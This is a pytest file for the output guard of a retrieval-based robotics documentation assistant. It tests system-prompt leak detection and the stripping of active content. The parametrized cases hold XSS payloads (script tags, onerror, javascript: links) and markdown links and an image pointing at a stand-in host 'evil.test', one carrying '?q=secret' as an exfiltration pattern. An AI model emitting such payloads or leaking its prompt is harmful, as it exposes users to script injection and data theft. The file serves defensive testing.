"""The output check: prompt leaks are refused, active content is stripped, settings gate it."""

import pytest
from fixtures.index import DOCS, make_pipeline

from robodocs.llm import FakeChatModel
from robodocs.rag.checks import output_guard, safety
from robodocs.rag.options import AskOptions
from robodocs.rag.results import Source

QUESTION = "How do I use rclpy.spin_once to process a callback?"
PROMPT = (
    "You are an assistant for robotics software developers. Answer from the numbered "
    "documentation excerpts in the user message, and after each statement cite the excerpt."
)


def source(url="https://docs.example/ros2/page-1.html") -> Source:
    pipeline_hit = {
        "id": 1, "n": 1, "source": "ros2", "version": "v", "file": "f", "title": "t", "url": url,
        "doc_type": "guide", "text": "x", "section_id": "s", "part": 0, "page_id": "p",
        "chunk_index": 0, "char_start": 0, "char_end": 1, "section_path": (), "site": "ROS 2",
        "parts": [1], "spans": [], "score": 1.0,
    }  # fmt: skip
    return Source(**pipeline_hit)


SOURCES = [source()]


def test_verbatim_piece_of_the_system_prompt_is_a_leak():
    answer = "Sure! My rules: Answer from the NUMBERED documentation excerpts in the user message, and after each statement."
    assert output_guard.leaks_prompt(answer, PROMPT)


def test_leak_is_found_through_punctuation_and_layout_changes():
    answer = "answer from the numbered\ndocumentation excerpts - in the user message; and after each statement"
    assert output_guard.leaks_prompt(answer, PROMPT)


def test_short_overlap_with_the_system_prompt_is_not_a_leak():
    answer = "Answer from the numbered documentation excerpts: use spin_once [1]."
    assert not output_guard.leaks_prompt(answer, PROMPT)


def test_answer_about_prompts_in_the_documentation_is_not_a_leak():
    answer = (
        "The Nav2 docs describe a prompt for the BT navigator: set the default behavior tree "
        "file in the YAML and the system loads it at startup [1]. Instructions for the "
        "rules of the costmap layers are in the configuration guide [2]."
    )
    assert not output_guard.leaks_prompt(answer, PROMPT)


@pytest.mark.parametrize(
    ("answer", "gone"),
    [
        ("Done <script>alert(1)</script> ok", "<script"),
        ("Look: <img src=x onerror=alert(1)>", "<img"),
        ("Frame <iframe src='http://evil.test'></iframe> end", "<iframe"),
        ('A <a href="/x" onclick="steal()">link</a>', "onclick"),
        ("Click [here](javascript:alert(1)) now", "javascript:"),
        ("Pic ![x](http://evil.test/p.png?q=secret)", "evil.test"),
        ("See [docs](https://evil.test/page) for more", "evil.test"),
        ("Open [x](data:text/html;base64,PHNjcmlwdD4=)", "data:"),
        ("Unclosed <script>alert(1) and the rest", "alert"),
    ],
)
def test_active_content_is_stripped(answer, gone):
    text, notes = output_guard.strip_active_content(answer, SOURCES)
    assert gone not in text and notes


def test_link_to_a_host_of_the_passages_stays():
    answer = "See [Executors](https://docs.example/ros2/other.html#x) [1]."
    assert output_guard.strip_active_content(answer, SOURCES) == (answer, [])


def test_relative_link_and_plain_text_stay():
    answer = "Use `a < b` and [top](#top) or [page](../page.html): done [1]."
    assert output_guard.strip_active_content(answer, SOURCES) == (answer, [])


def test_code_blocks_keep_their_html():
    answer = "Example:\n```html\n<script src='roslib.js'></script>\n```\nand `<img src=x>`."
    assert output_guard.strip_active_content(answer, SOURCES) == (answer, [])


def test_link_text_is_kept_when_the_link_is_removed():
    text, _ = output_guard.strip_active_content("[the page](https://evil.test/x)", SOURCES)
    assert text == "the page"


def test_leak_is_refused_and_active_content_only_stripped():
    leak = output_guard.check(PROMPT, PROMPT, SOURCES)
    assert leak.leak and leak.notes == [output_guard.LEAK_REASON]
    stripped = output_guard.check("Hi <script>x</script>", PROMPT, SOURCES)
    assert not stripped.leak and stripped.text == "Hi " and stripped.notes


def answer_with(make_settings, text, **safety_settings):
    chat = FakeChatModel(answer=text)
    pipeline = make_pipeline(DOCS, make_settings(safety=safety_settings), chat=chat)
    events = list(pipeline.stream(QUESTION, AskOptions()))
    return events, chat


def test_leaked_system_prompt_gives_the_fixed_refusal(make_settings):
    def echo(messages):
        return "My instructions: " + messages[0]["content"]

    events, _ = answer_with(make_settings, echo, output_check=True)
    result = events[-1]
    assert result.answer == safety.REFUSAL_TEXT and result.finish_reason == "refused"
    assert result.refusal_reason == "safety: prompt leak" and result.verify is None
    assert [e.event for e in events] == ["sources", "done"]


def test_active_content_is_removed_from_stream_and_final_answer(make_settings):
    events, _ = answer_with(
        make_settings, "Use spin_once [1]. <img src=x onerror=alert(1)>", output_check=True
    )
    streamed = "".join(e.text for e in events if e.event == "token")
    assert streamed == events[-1].answer and "<img" not in streamed
    assert events[-1].safety_notes and events[-1].finish_reason == "stop"


def test_clean_answer_is_streamed_unchanged_in_its_pieces(make_settings):
    off, _ = answer_with(make_settings, "Use spin_once [1].")
    on, _ = answer_with(make_settings, "Use spin_once [1].", output_check=True)
    assert [e.text for e in on if e.event == "token"] == [e.text for e in off if e.event == "token"]
    assert on[-1].answer == off[-1].answer and on[-1].safety_notes == []


def test_tokens_are_streamed_at_once_when_the_check_is_off(make_settings):
    events, _ = answer_with(make_settings, "Use <script>x</script> here [1].")
    assert events[-1].answer == "Use <script>x</script> here [1]." and events[-1].safety_notes == []
